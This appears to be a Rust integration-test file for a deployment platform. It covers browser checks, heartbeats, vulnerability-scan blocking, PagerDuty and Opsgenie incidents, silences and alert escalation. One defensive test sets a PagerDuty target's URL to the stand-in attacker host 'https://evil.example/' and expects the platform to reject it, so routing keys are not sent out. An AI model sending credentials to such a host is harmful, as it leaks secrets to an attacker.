    // Its failure's screenshot and trace are kept, and said to be.
    assert!(down["failure_at"].as_i64().is_some(), "{down}");
    let (st, png) = call_raw(&w.api, "GET", &format!("{base}/checks/home/screenshot")).await;
    assert_eq!((st, png.as_slice()), (StatusCode::OK, &b"\x89PNG fake"[..]));
    assert_eq!(call_raw(&w.api, "GET", &format!("{base}/checks/home/trace")).await.1, b"PK fake");
    assert_eq!(call_raw(&w.api, "GET", &format!("{base}/checks/other/trace")).await.0, StatusCode::NOT_FOUND);
    // A preview's head runs production's browser checks once (Vercel's deployment checks; roll
    // previews folds them into its status): each result names its deployment, and a new head's
    // replaces the last one's.
    let check = |script: &str| json!({"checks": [{"name": "home", "path": "/", "every_s": 300, "browser": script}]});
    call(&w.api, "PUT", &base, Some(check(script))).await;
    let pv = format!("/v1/apps/services/{id}/environments/pv-1");
    assert_eq!(call(&w.api, "PUT", &pv, Some(json!({"ephemeral": true}))).await.0, StatusCode::OK);
    let head = |w: &World| {
        let (api, pv) = (w.api.clone(), pv.clone());
        async move {
            let (_, d) = call(&api, "POST", &format!("{pv}/deploys"), Some(json!({}))).await;
            d["id"].as_str().unwrap().to_string()
        }
    };
    let result_for = |dep: String| {
        let (api, pv) = (w.api.clone(), pv.clone());
        async move {
            for _ in 0..500 {
                let st = call(&api, "GET", &pv, None).await.1["check_states"][0].clone();
                if st["deployment"] == dep.as_str() && !st["up"].is_null() {
                    return st;
                }
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            panic!("no result for {dep}");
        }
    };
    let d1 = head(&w).await;
    settled(&w, &id, "pv-1", &d1).await;
    let st = result_for(d1.clone()).await;
    assert_eq!((st["name"].as_str(), st["up"].as_bool(), st["status"].as_u64()), (Some("home"), Some(true), Some(200)), "{st}");
    // Production's check changes and the next head fails it, at once (no second try).
    call(&w.api, "PUT", &base, Some(check("throw new Error('no sign-in button')"))).await;
    let d2 = head(&w).await;
    settled(&w, &id, "pv-1", &d2).await;
    let st = result_for(d2).await;
    assert_eq!((st["up"].as_bool(), st["error"].as_str()), (Some(false), Some("new Error('no sign-in button')")), "{st}");
    assert_eq!(w.fake.build_trees.lock().len(), 1, "still the one image");
}

/// Heartbeats (Healthchecks', Cronitor's): something outside roll pings its URL; one that
/// doesn't within its period and grace is `heartbeat.missed` once, the next ping resolves it. The
/// URL is shown once, when the heartbeat is added, and a kept heartbeat keeps it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn heartbeats_ping_and_go_missed() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let h = host(&svc["environments"][0]["url"]);
    let base = format!("/v1/apps/services/{id}/environments/production");
    for bad in [json!([{"name": "b", "every_s": 5}]), json!([{"name": "b", "every_s": 3600, "url": "x"}]), json!([{"name": "b", "every_s": 3600}, {"name": "b", "every_s": 60}])] {
        assert_eq!(call(&w.api, "PUT", &base, Some(json!({"heartbeats": bad}))).await.0, StatusCode::BAD_REQUEST, "{bad}");
    }
    // Private: a heartbeat's token is a ping's own way in.
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"access": {"token": "aaaaaaaabbbbbbbbccccdddd"}, "heartbeats": [{"name": "backup", "every_s": 3600}]}))).await;
    assert_eq!((st, env["private"].as_bool()), (StatusCode::OK, Some(true)), "{env}");
    let url = env["heartbeat_urls"]["backup"].as_str().unwrap().to_string();
    let path = format!("/__roll/{}", url.split_once("/__roll/").unwrap().1);
    let token = path.rsplit('/').next().unwrap().to_string();
    let read = call(&w.api, "GET", &base, None).await.1;
    assert!(read["heartbeat_urls"].is_null() && !read.to_string().contains(&token), "the URL is shown once: {read}");
    let ping = |path: String| {
        let public = w.public.clone();
        let req = Request::builder().method("POST").uri(path).header("host", h.clone()).body(Body::empty()).unwrap();
        async move { public.oneshot(req).await.unwrap().status() }
    };
    assert_eq!(ping("/__roll/heartbeat/hb_wrong".into()).await, StatusCode::NOT_FOUND);
    assert_eq!(ping(path.clone()).await, StatusCode::OK);
    let state = call(&w.api, "GET", &base, None).await.1["heartbeat_states"][0].clone();
    assert!(state["last_ping_at"].is_i64() && state["missed"] == false, "{state}");
    // Past its hour and five minutes' grace: missed once, however many passes.
    let late = state["last_ping_at"].as_i64().unwrap() + 3_900_000;
    w.apps.cron_pass(late).await;
    w.apps.cron_pass(late + 60_000).await;
    assert_eq!(call(&w.api, "GET", &base, None).await.1["heartbeat_states"][0]["missed"], true);
    // A kept heartbeat keeps its URL; the next ping resolves the miss.
    let (_, env) = call(&w.api, "PUT", &base, Some(json!({"heartbeats": [{"name": "backup", "every_s": 7200, "grace_s": 60}]}))).await;
    assert!(env["heartbeat_urls"].is_null() && env["heartbeats"][0]["every_s"] == 7200, "{env}");
    assert_eq!(ping(path).await, StatusCode::OK);
    assert_eq!(call(&w.api, "GET", &base, None).await.1["heartbeat_states"][0]["missed"], false);
    let ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    let kinds: Vec<&str> = ev["events"].as_array().unwrap().iter().filter(|e| e["data"]["heartbeat"] == "backup").map(|e| e["kind"].as_str().unwrap()).collect();
    assert_eq!(kinds, ["heartbeat.missed", "alert.resolved"], "missed once, then resolved: {ev}");
    // Missed again and removed while it is: its alert resolves (nothing would ping it now).
    w.apps.cron_pass(code_sql::now_ms() + 7_400_000).await;
    let ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    let missed: Vec<i64> = ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "heartbeat.missed" && e["data"]["heartbeat"] == "backup").map(|e| e["seq"].as_i64().unwrap()).collect();
    assert_eq!(missed.len(), 2, "missed again: {ev}");
    let alerts = format!("/v1/apps/projects/{}/alerts", w.project);
    let open = || async { call(&w.api, "GET", &alerts, None).await.1.as_array().unwrap().len() };
    // Removed at once, before the notifier has written the miss's alert: the removal still
    // resolves it (decided from the heartbeat's missed state, not from alert rows).
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"heartbeats": []}))).await.0, StatusCode::OK);
    let all = format!("{alerts}?state=all");
    let mut alert = Value::Null;
    for _ in 0..400 {
        alert = call(&w.api, "GET", &all, None).await.1.as_array().unwrap().iter().find(|a| a["seq"] == missed[1]).cloned().unwrap_or(Value::Null);
        if alert["closed_at"].is_i64() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(alert["closed_at"].is_i64(), "the second miss's alert opened and the removal closed it: {alert}");
    let ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    assert!(ev["events"].as_array().unwrap().iter().any(|e| e["kind"] == "alert.resolved" && e["data"]["removed"] == true && e["data"]["heartbeat"] == "backup"), "{ev}");
    assert_eq!(open().await, 0, "the removed heartbeat's alert closed");
}

/// Images scanned for known vulnerabilities (Cloud Run's Artifact Analysis): beside the rollout,
/// counts on the deployment and the findings most severe first; new ones at high or worse are
/// `deploy.vulnerable`; `run.block_on` scans first and fails a deploy that has one, never a
/// rollback.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn images_are_scanned_and_block_on_holds_a_deploy() {
    use apps_control::model::{Severity, Vulnerability};
    let w = world().await;
    let v = |id: &str, severity: Severity, fixed: Option<&str>| Vulnerability { id: id.into(), severity, package: "openssl".into(), installed: "3.0.1".into(), fixed: fixed.map(String::from), title: None, target: "debian 12".into() };
    *w.fake.scan_findings.lock() = Some(vec![v("CVE-1", Severity::Critical, Some("3.0.2")), v("CVE-2", Severity::High, None), v("CVE-3", Severity::Low, None)]);
    let (svc, first) = image_service(&w, "web", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    let first = first["id"].as_str().unwrap().to_string();
    // Beside the rollout: read back once it's kept.
    let mut d = Value::Null;
    for _ in 0..200 {
        d = call(&w.api, "GET", &format!("{env}/deploys/{first}"), None).await.1;
        if !d["vulnerabilities"].is_null() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let s = &d["vulnerabilities"];
    assert_eq!((s["critical"].as_u64(), s["high"].as_u64(), s["low"].as_u64(), s["fixable"].as_u64()), (Some(1), Some(1), Some(1), Some(1)), "{d}");
    assert_eq!(call(&w.api, "GET", &format!("{env}/deploys"), None).await.1[0]["vulnerabilities"]["critical"], 1, "the list has the counts too");
    let (_, list) = call(&w.api, "GET", &format!("{env}/deploys/{first}/vulnerabilities?severity=high"), None).await;
    let ids: Vec<&str> = list["vulnerabilities"].as_array().unwrap().iter().map(|v| v["id"].as_str().unwrap()).collect();
    assert_eq!(ids, ["CVE-1", "CVE-2"], "{list}");
    assert_eq!(call(&w.api, "GET", &format!("{env}/deploys/{first}/vulnerabilities?severity=bad"), None).await.0, StatusCode::BAD_REQUEST);
    // Its SBOM, from the same scan (CycloneDX).
    assert_eq!(s["sbom"], true, "{d}");
    let (st, sbom) = call(&w.api, "GET", &format!("{env}/deploys/{first}/sbom"), None).await;
    assert_eq!((st, sbom["bomFormat"].as_str()), (StatusCode::OK, Some("CycloneDX")), "{sbom}");
    // With block_on, a deploy whose image has one fails before it goes live.
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"block_on": "unknown"}}))).await.0, StatusCode::BAD_REQUEST);
    let (st, r) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"block_on": "critical"}}))).await;
    assert_eq!(st, StatusCode::OK, "{r}");
    let (_, r) = call(&w.api, "POST", &format!("{env}/redeploy"), Some(json!({}))).await;
    let held = settled(&w, &id, "production", r["id"].as_str().unwrap()).await;
    assert_eq!(held["status"], "failed", "{held}");
    assert!(held["error"].as_str().unwrap().contains("1 known vulnerability at critical or worse"), "{held}");
    assert_eq!(call(&w.api, "GET", &env, None).await.1["active"]["id"], first.as_str(), "the live one keeps serving");
    // A rollback is never held.
    let (st, rb) = call(&w.api, "POST", &format!("{env}/deploys/{first}/rollback"), None).await;
    assert!(st.is_success(), "{rb}");
    assert_eq!(settled(&w, &id, "production", rb["id"].as_str().unwrap()).await["status"], "active");
    // Fixed: it goes live, and nothing new at high or worse says so again.
    *w.fake.scan_findings.lock() = Some(vec![v("CVE-2", Severity::High, None)]);
    let (_, r) = call(&w.api, "POST", &format!("{env}/redeploy"), Some(json!({}))).await;
    assert_eq!(settled(&w, &id, "production", r["id"].as_str().unwrap()).await["status"], "active");
    let ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    let found: Vec<&Value> = ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "deploy.vulnerable").collect();
    assert_eq!(found.len(), 1, "{ev}");
    assert_eq!((found[0]["deployment"].as_str(), found[0]["data"]["new"].as_u64()), (Some(first.as_str()), Some(2)), "{ev}");
    // A day on, the live one is scanned again: an advisory out since is new.
    let live = r["id"].as_str().unwrap().to_string();
    for _ in 0..200 {
        if !call(&w.api, "GET", &format!("{env}/deploys/{live}"), None).await.1["vulnerabilities"].is_null() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    *w.fake.scan_findings.lock() = Some(vec![v("CVE-2", Severity::High, None), v("CVE-9", Severity::Critical, Some("3.0.9"))]);
    w.apps.cron_pass(code_sql::now_ms() + 25 * 3_600_000).await;
    let mut again = Vec::new();
    for _ in 0..200 {
        let ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
        again = ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "deploy.vulnerable" && e["deployment"] == live.as_str()).map(|e| e["data"]["ids"].clone()).collect();
        if !again.is_empty() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(again, [json!(["CVE-9"])], "only what's new since its last scan");
}

/// PagerDuty and Opsgenie targets (Heroku's, Cloud Monitoring's): a failure opens an incident
/// keyed by its service, environment and alert, a resolved alert or the next good deploy closes
/// it; the key goes with each call and never comes back.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn on_call_targets_open_and_close_incidents() {
    let got: Arc<parking_lot::Mutex<Vec<(String, axum::http::HeaderMap, Value)>>> = Default::default();
    let g = got.clone();
    let app = axum::Router::new().fallback(move |uri: axum::http::Uri, h: axum::http::HeaderMap, b: bytes::Bytes| {
        let g = g.clone();
        async move {
            g.lock().push((uri.to_string(), h, serde_json::from_slice(&b).unwrap_or(Value::Null)));
            StatusCode::ACCEPTED
        }
    });
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = l.local_addr().unwrap();
    tokio::spawn(axum::serve(l, app).into_future());
    let w = world_full(
        |c| {
            c.oncall_apis = apps_control::OncallApis { pagerduty_us: format!("http://{at}/pd"), pagerduty_eu: format!("http://{at}/pd-eu"), opsgenie_us: format!("http://{at}/og"), opsgenie_eu: format!("http://{at}/og-eu") };
            c.web_url = Some("https://roll.example".into());
        },
        false,
        |_| {},
    )
    .await;
    // Deployed before the targets: its first deploy's event isn't theirs.
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/projects/{}/notifications", w.project);
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"kind": "pagerduty"}))).await.0, StatusCode::BAD_REQUEST, "its routing key");
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"kind": "pagerduty", "routing_key": "r0ut1ng", "url": "https://evil.example/"}))).await.0, StatusCode::BAD_REQUEST, "never a URL of the tenant's");
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"kind": "webhook", "url": format!("http://{at}/x"), "routing_key": "x"}))).await.0, StatusCode::BAD_REQUEST);
    let (st, pd) = call(&w.api, "POST", &base, Some(json!({"kind": "pagerduty", "routing_key": "r0ut1ngk3y", "events": ["deploy.failed", "alert.memory"]}))).await;
    assert_eq!((st, pd["kind"].as_str(), pd.get("secret")), (StatusCode::CREATED, Some("pagerduty"), None), "{pd}");
    let pd_id = pd["id"].as_str().unwrap().to_string();
    let (st, og) = call(&w.api, "POST", &base, Some(json!({"kind": "opsgenie", "api_key": "g3n1e", "region": "eu", "events": ["alert.memory"]}))).await;
    assert_eq!(st, StatusCode::CREATED, "{og}");
    assert!(!call(&w.api, "GET", &base, None).await.1.to_string().contains("r0ut1ngk3y"), "the key never comes back");
    for (kind, data) in [("deploy.failed", json!({"error": "health check"})), ("alert.memory", json!({"value": 95, "limit_mb": 512, "threshold": 90})), ("alert.resolved", json!({"alert": "alert.memory"})), ("deploy.active", json!({}))] {
        let sid = id.clone();
        w.apps.db(move |s| s.add_event(kind, &sid, "production", None, &data)).await.unwrap();
    }
    // One a pass (two seconds apart) for an on-call target: in order. The first deploy's own
    // `deploy.active` (queued once the targets were there) closes nothing yet: left out.
    let pd = |seen: &[(String, axum::http::HeaderMap, Value)]| -> Vec<Value> {
        seen.iter().filter(|(u, ..)| u == "/pd").map(|(.., b)| b.clone()).skip_while(|b| b["event_action"] == "resolve").collect()
    };
    let mut seen = Vec::new();
    for _ in 0..400 {
        seen = got.lock().clone();
        if pd(&seen).len() >= 4 && seen.iter().filter(|(u, ..)| u.starts_with("/og-eu")).count() >= 2 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    let pd_calls = pd(&seen);
    let key = |k: &str| format!("roll:{id}/production/{k}");
    let actions: Vec<(String, String)> = pd_calls.iter().map(|b| (b["event_action"].as_str().unwrap().to_string(), b["dedup_key"].as_str().unwrap().to_string())).collect();
    assert_eq!(actions, vec![("trigger".into(), key("deploy.failed")), ("trigger".into(), key("alert.memory")), ("resolve".into(), key("alert.memory")), ("resolve".into(), key("deploy.failed"))], "the next good deploy closes the failed one's: {pd_calls:?}");
    assert_eq!((pd_calls[0]["routing_key"].as_str(), pd_calls[0]["payload"]["severity"].as_str()), (Some("r0ut1ngk3y"), Some("error")), "{:?}", pd_calls[0]);
    // Opsgenie (its EU region): an alert by alias, closed by alias.
    let og_calls: Vec<&(String, axum::http::HeaderMap, Value)> = seen.iter().filter(|(u, ..)| u.starts_with("/og-eu")).collect();
    assert_eq!(og_calls.len(), 2, "{seen:?}");
    assert_eq!((og_calls[0].1["authorization"].to_str().unwrap(), og_calls[0].2["alias"].as_str(), og_calls[0].2["priority"].as_str()), ("GenieKey g3n1e", Some(key("alert.memory").as_str()), Some("P3")));
    assert!(og_calls[1].0.ends_with("/close?identifierType=alias") && og_calls[1].0.contains("alert.memory"), "{}", og_calls[1].0);
    // A page resolved since isn't sent again: it would open the incident again.
    let pd_log = call(&w.api, "GET", &format!("{base}/{pd_id}/deliveries"), None).await.1;
    let failed = pd_log.as_array().unwrap().iter().find(|d| d["kind"] == "deploy.failed").unwrap();
    let again = format!("{base}/{pd_id}/deliveries/{}/redeliver", failed["id"].as_str().unwrap());
    assert_eq!(call(&w.api, "POST", &again, None).await.0, StatusCode::CONFLICT, "{pd_log}");
    // A silence (Cloud Monitoring's snooze): its alert pages no one while it's open; another
    // alert still does.
    let silences = format!("/v1/apps/services/{id}/environments/production/silences");
    let until = code_sql::now_ms() + 3_600_000;
    assert_eq!(call(&w.api, "POST", &silences, Some(json!({"until": until, "reason": "x", "alerts": ["deploy.active"]}))).await.0, StatusCode::BAD_REQUEST, "only alerts");
    // A repeating one (Better Stack's maintenance windows): weekly, a year unless it says.
    let (st, weekly) = call(&w.api, "POST", &silences, Some(json!({"reason": "backups", "every": {"windows": [{"from": "sat 02:00", "to": "sat 04:00"}], "timezone": "Europe/Berlin"}}))).await;
    assert_eq!((st, weekly["every"]["windows"][0]["from"].as_str()), (StatusCode::CREATED, Some("sat 02:00")), "{weekly}");
    assert!(weekly["until"].as_i64().unwrap() > code_sql::now_ms() + 300 * 86_400_000, "{weekly}");
    assert_eq!(call(&w.api, "DELETE", &format!("{silences}/{}", weekly["id"].as_str().unwrap()), None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(call(&w.api, "POST", &silences, Some(json!({"reason": "x", "every": {"windows": [{"from": "sat 02:00", "to": "sat 02:00"}]}}))).await.0, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "POST", &silences, Some(json!({"reason": "x"}))).await.0, StatusCode::BAD_REQUEST, "a one-off has an end");
    let (st, sil) = call(&w.api, "POST", &silences, Some(json!({"until": until, "reason": "db migration", "alerts": ["alert.memory"]}))).await;
    assert_eq!((st, sil["alerts"].clone()), (StatusCode::CREATED, json!(["alert.memory"])), "{sil}");
    assert_eq!(call(&w.api, "GET", &silences, None).await.1.as_array().map(Vec::len), Some(1));
    let before = seen.len();
    for (kind, data) in [("alert.memory", json!({"value": 97, "limit_mb": 512, "threshold": 90})), ("deploy.failed", json!({"error": "again"}))] {
        let sid = id.clone();
        w.apps.db(move |s| s.add_event(kind, &sid, "production", None, &data)).await.unwrap();
    }
    for _ in 0..400 {
        seen = got.lock().clone();
        if seen[before..].iter().any(|(u, _, b)| u == "/pd" && b["dedup_key"] == key("deploy.failed").as_str() && b["event_action"] == "trigger") {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    let after: Vec<String> = seen[before..].iter().map(|(u, _, b)| format!("{u} {}", b["dedup_key"].as_str().or(b["alias"].as_str()).unwrap_or(""))).collect();
    assert!(after.iter().any(|c| c.contains("deploy.failed")) && !after.iter().any(|c| c.contains("alert.memory")), "the silenced alert paged no one: {after:?}");
    assert_eq!(call(&w.api, "DELETE", &format!("{silences}/{}", sil["id"].as_str().unwrap()), None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(call(&w.api, "GET", &silences, None).await.1, json!([]));
    // Ended with its alert still open (no resolve since): it pages now, as a snooze's end does.
    let mut paged = false;
    for _ in 0..400 {
        seen = got.lock().clone();
        if seen[before..].iter().any(|(u, _, b)| u == "/pd" && b["dedup_key"] == key("alert.memory").as_str() && b["event_action"] == "trigger") {
            paged = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert!(paged, "the held alert went out when the silence ended");
    // Open alerts (Better Stack's): the failed deploy and the memory alert, newest first, until
    // something closes their keys.
    let alerts = format!("/v1/apps/projects/{}/alerts", w.project);
    let kinds = |v: &Value| v.as_array().unwrap().iter().map(|a| a["kind"].as_str().unwrap().to_string()).collect::<Vec<_>>();
    let (st, list) = call(&w.api, "GET", &alerts, None).await;
    assert_eq!((st, kinds(&list)), (StatusCode::OK, vec!["deploy.failed".to_string(), "alert.memory".into()]), "{list}");
    assert_eq!(list[1]["acked"], Value::Null, "{list}");
    // Acknowledged once: again changes nothing, an unknown one is a 404.
    let failed = list[0]["id"].as_str().unwrap().to_string();
    let (st, a) = call(&w.api, "POST", &format!("{alerts}/{failed}/ack"), None).await;
    assert_eq!((st, a["acked"]["by"].is_string()), (StatusCode::OK, true), "{a}");
    assert_eq!(call(&w.api, "POST", &format!("{alerts}/{failed}/ack"), None).await.1["acked"], a["acked"], "who acknowledged first stays");
    assert_eq!(call(&w.api, "POST", &format!("{alerts}/alr_nope/ack"), None).await.0, StatusCode::NOT_FOUND);
    // Another project's alert, by its id: a 404, and it stays unacknowledged. Read by id, as
    // the ack page does (past the newest 100 too).
    let memory = list[1]["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "POST", &format!("/v1/apps/projects/prj_other/alerts/{memory}/ack"), None).await.0, StatusCode::NOT_FOUND);
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/projects/prj_other/alerts/{memory}"), None).await.0, StatusCode::NOT_FOUND);
    let (st, one) = call(&w.api, "GET", &format!("{alerts}/{memory}"), None).await;
    assert_eq!((st, &one["kind"], &one["acked"]), (StatusCode::OK, &json!("alert.memory"), &Value::Null), "{one}");
    let ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    let n = |k: &str| ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == k).count();
    assert_eq!((n("alert.acked"), n("audit.alert.acked")), (1, 1), "an event targets can ask for, and the audit trail's");
    // Escalation (Better Stack's policies): to another target, never itself nor round.
    let (st, esc) = call(&w.api, "POST", &base, Some(json!({"kind": "webhook", "url": format!("http://{at}/esc"), "events": ["check.down"]}))).await;
    assert_eq!(st, StatusCode::CREATED, "{esc}");
    let esc_id = esc["id"].as_str().unwrap().to_string();
    let target = format!("{base}/{pd_id}");
    assert_eq!(call(&w.api, "PATCH", &target, Some(json!({"escalate": {"after_min": 15, "to": pd_id}}))).await.0, StatusCode::BAD_REQUEST, "not itself");
    assert_eq!(call(&w.api, "PATCH", &target, Some(json!({"escalate": {"after_min": 2, "to": esc_id}}))).await.0, StatusCode::BAD_REQUEST, "5–1440 minutes");
    let (st, t) = call(&w.api, "PATCH", &target, Some(json!({"escalate": {"after_min": 15, "to": esc_id}}))).await;
    assert_eq!((st, t["escalate"]["to"].as_str()), (StatusCode::OK, Some(esc_id.as_str())), "{t}");
    assert_eq!(call(&w.api, "PATCH", &format!("{base}/{esc_id}"), Some(json!({"escalate": {"after_min": 15, "to": pd_id}}))).await.0, StatusCode::BAD_REQUEST, "a loop");
    let event = |kind: &'static str, data: Value| {
        let (apps, sid) = (w.apps.clone(), id.clone());
        async move { apps.db(move |s| s.add_event(kind, &sid, "production", None, &data)).await.unwrap() }
    };
    let escalated = || async { call(&w.api, "GET", &format!("{base}/{esc_id}/deliveries"), None).await.1.as_array().unwrap().iter().map(|d| d["kind"].as_str().unwrap().to_string()).collect::<Vec<_>>() };
    let mut list = Value::Null;
    // Acknowledged before its 15 minutes are up: nothing escalates, however late a pass runs.
    event("deploy.active", json!({})).await;
    event("deploy.failed", json!({"error": "once more"})).await;
    for _ in 0..400 {
        list = call(&w.api, "GET", &alerts, None).await.1;
        if list.as_array().unwrap().iter().any(|a| a["kind"] == "deploy.failed" && a["id"] != failed.as_str()) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let early = list.as_array().unwrap().iter().find(|a| a["kind"] == "deploy.failed" && a["id"] != failed.as_str()).expect("a new failed-deploy alert")["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "POST", &format!("{alerts}/{early}/ack"), None).await.0, StatusCode::OK);
    w.apps.escalate_due(code_sql::now_ms() + 16 * 60_000).await;
    assert!(escalated().await.is_empty(), "acknowledged in time");
    // A resolve closes the memory alert (acknowledging it now is a conflict); it opens again.
    event("alert.resolved", json!({"alert": "alert.memory"})).await;
    for _ in 0..400 {
        list = call(&w.api, "GET", &alerts, None).await.1;
        if kinds(&list) == ["deploy.failed"] {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(kinds(&list), ["deploy.failed"], "{list}");
    assert_eq!(call(&w.api, "POST", &format!("{alerts}/{memory}/ack"), None).await.0, StatusCode::CONFLICT, "closed");
    // What closed is the project's history: read back newest first, a page at a time, with when
    // it closed and who had acknowledged it; never among the open ones.
    let ids = |v: &Value| v.as_array().unwrap().iter().map(|a| a["id"].as_str().unwrap().to_string()).collect::<Vec<_>>();
    let (st, closed) = call(&w.api, "GET", &format!("{alerts}?state=closed&limit=1"), None).await;
    assert_eq!((st, ids(&closed)), (StatusCode::OK, vec![failed.clone()]), "the first failed deploy, closed by the one that went live: {closed}");
    assert!(closed[0]["closed_at"].as_i64().unwrap() >= closed[0]["opened_at"].as_i64().unwrap() && closed[0]["acked"]["by"].is_string(), "{closed}");
    let (_, older) = call(&w.api, "GET", &format!("{alerts}?state=closed&limit=1&before={}", closed[0]["seq"]), None).await;
    assert_eq!(ids(&older), std::slice::from_ref(&memory), "the page before it: {older}");
    let (_, all) = call(&w.api, "GET", &format!("{alerts}?state=all&limit=3"), None).await;
    assert_eq!(ids(&all), [early.clone(), failed.clone(), memory.clone()], "open and closed together: {all}");
    assert_eq!(call(&w.api, "GET", &format!("{alerts}?state=shut"), None).await.0, StatusCode::BAD_REQUEST);
    // Where it escalates gets the alert first-hand too: the escalation is still sent.
    assert_eq!(call(&w.api, "PATCH", &format!("{base}/{esc_id}"), Some(json!({"events": ["check.down", "alert.memory"]}))).await.0, StatusCode::OK);
    event("alert.memory", json!({"value": 99, "limit_mb": 512, "threshold": 90})).await;
    for _ in 0..400 {
        list = call(&w.api, "GET", &alerts, None).await.1;
        if kinds(&list).len() == 2 && escalated().await.len() == 1 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let again = list[0]["id"].as_str().unwrap().to_string();
    assert_eq!((list[0]["kind"].as_str(), again != memory), (Some("alert.memory"), true), "a new incident: {list}");
    assert_eq!(escalated().await, ["alert.memory"], "first-hand");
    // Unacknowledged past its 15 minutes, but silenced: nothing escalates until it's over, then
    // once, whatever passes run.
    let (_, quiet) = call(&w.api, "POST", &silences, Some(json!({"until": until, "reason": "load test", "alerts": ["alert.memory"]}))).await;
    let later = code_sql::now_ms() + 16 * 60_000;
    w.apps.escalate_due(later).await;
    assert_eq!(escalated().await, ["alert.memory"], "silenced");
    assert_eq!(call(&w.api, "DELETE", &format!("{silences}/{}", quiet["id"].as_str().unwrap()), None).await.0, StatusCode::NO_CONTENT);
    w.apps.escalate_due(later + 2 * 60_000).await;
    w.apps.escalate_due(later + 5 * 60_000).await;
    assert_eq!(escalated().await, ["alert.memory", "alert.memory"], "escalated to its target once, beside the first-hand one");
    let mut sent = None;
    for _ in 0..400 {
        sent = got.lock().iter().find(|(u, .., b)| u == "/esc" && b["escalated"] == true).map(|(.., b)| b.clone());
        if sent.is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let sent = sent.expect("the escalation was delivered");
    assert_eq!((sent["escalated"].as_bool(), sent["alert"].as_str()), (Some(true), Some(again.as_str())), "{sent}");
    assert!(sent["title"].as_str().unwrap().starts_with("Escalated: "), "{sent}");
    assert!(sent["ack_url"].as_str().unwrap().starts_with(&format!("https://roll.example/app/apps/alerts?project={}&alert={again}", w.project)), "{sent}");
    assert!(call(&w.api, "GET", &alerts, None).await.1[0]["escalated_at"].is_i64());
    // Whoever it was escalated to hears it close.
    event("alert.resolved", json!({"alert": "alert.memory"})).await;
    let mut heard = Vec::new();
    for _ in 0..400 {
        heard = escalated().await;
        if heard.contains(&"alert.resolved".to_string()) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(heard.contains(&"alert.resolved".to_string()), "{heard:?}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_failed_deploy_is_sent_to_the_projects_targets_signed_and_retried() {
    use hmac::Mac;
    let w = world().await;
    // A receiver that answers 200, and one that keeps failing.
    let got: Arc<parking_lot::Mutex<Vec<(axum::http::HeaderMap, Value)>>> = Default::default();
    let g = got.clone();
    let ok = axum::Router::new().route("/hook", axum::routing::post(move |h: axum::http::HeaderMap, b: bytes::Bytes| {
        let g = g.clone();
        async move {
            g.lock().push((h, serde_json::from_slice(&b).unwrap()));
            StatusCode::OK
        }
    }));
    let bad = axum::Router::new().fallback(|| async { (StatusCode::INTERNAL_SERVER_ERROR, "down") });
    let serve = |app: axum::Router| async move {
        let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let a = l.local_addr().unwrap();
        tokio::spawn(axum::serve(l, app).into_future());
        a
    };
    let (ok_at, bad_at) = (serve(ok).await, serve(bad).await);
    let base = format!("/v1/apps/projects/{}/notifications", w.project);
    let (st, hook) = call(&w.api, "POST", &base, Some(json!({"url": format!("http://{ok_at}/hook")}))).await;
    assert_eq!(st, StatusCode::CREATED, "{hook}");
    let secret = hook["secret"].as_str().unwrap().to_string();
    let (_, down) = call(&w.api, "POST", &base, Some(json!({"kind": "webhook", "url": format!("http://{bad_at}/x"), "events": ["deploy.failed"]}))).await;
    let (_, list) = call(&w.api, "GET", &base, None).await;
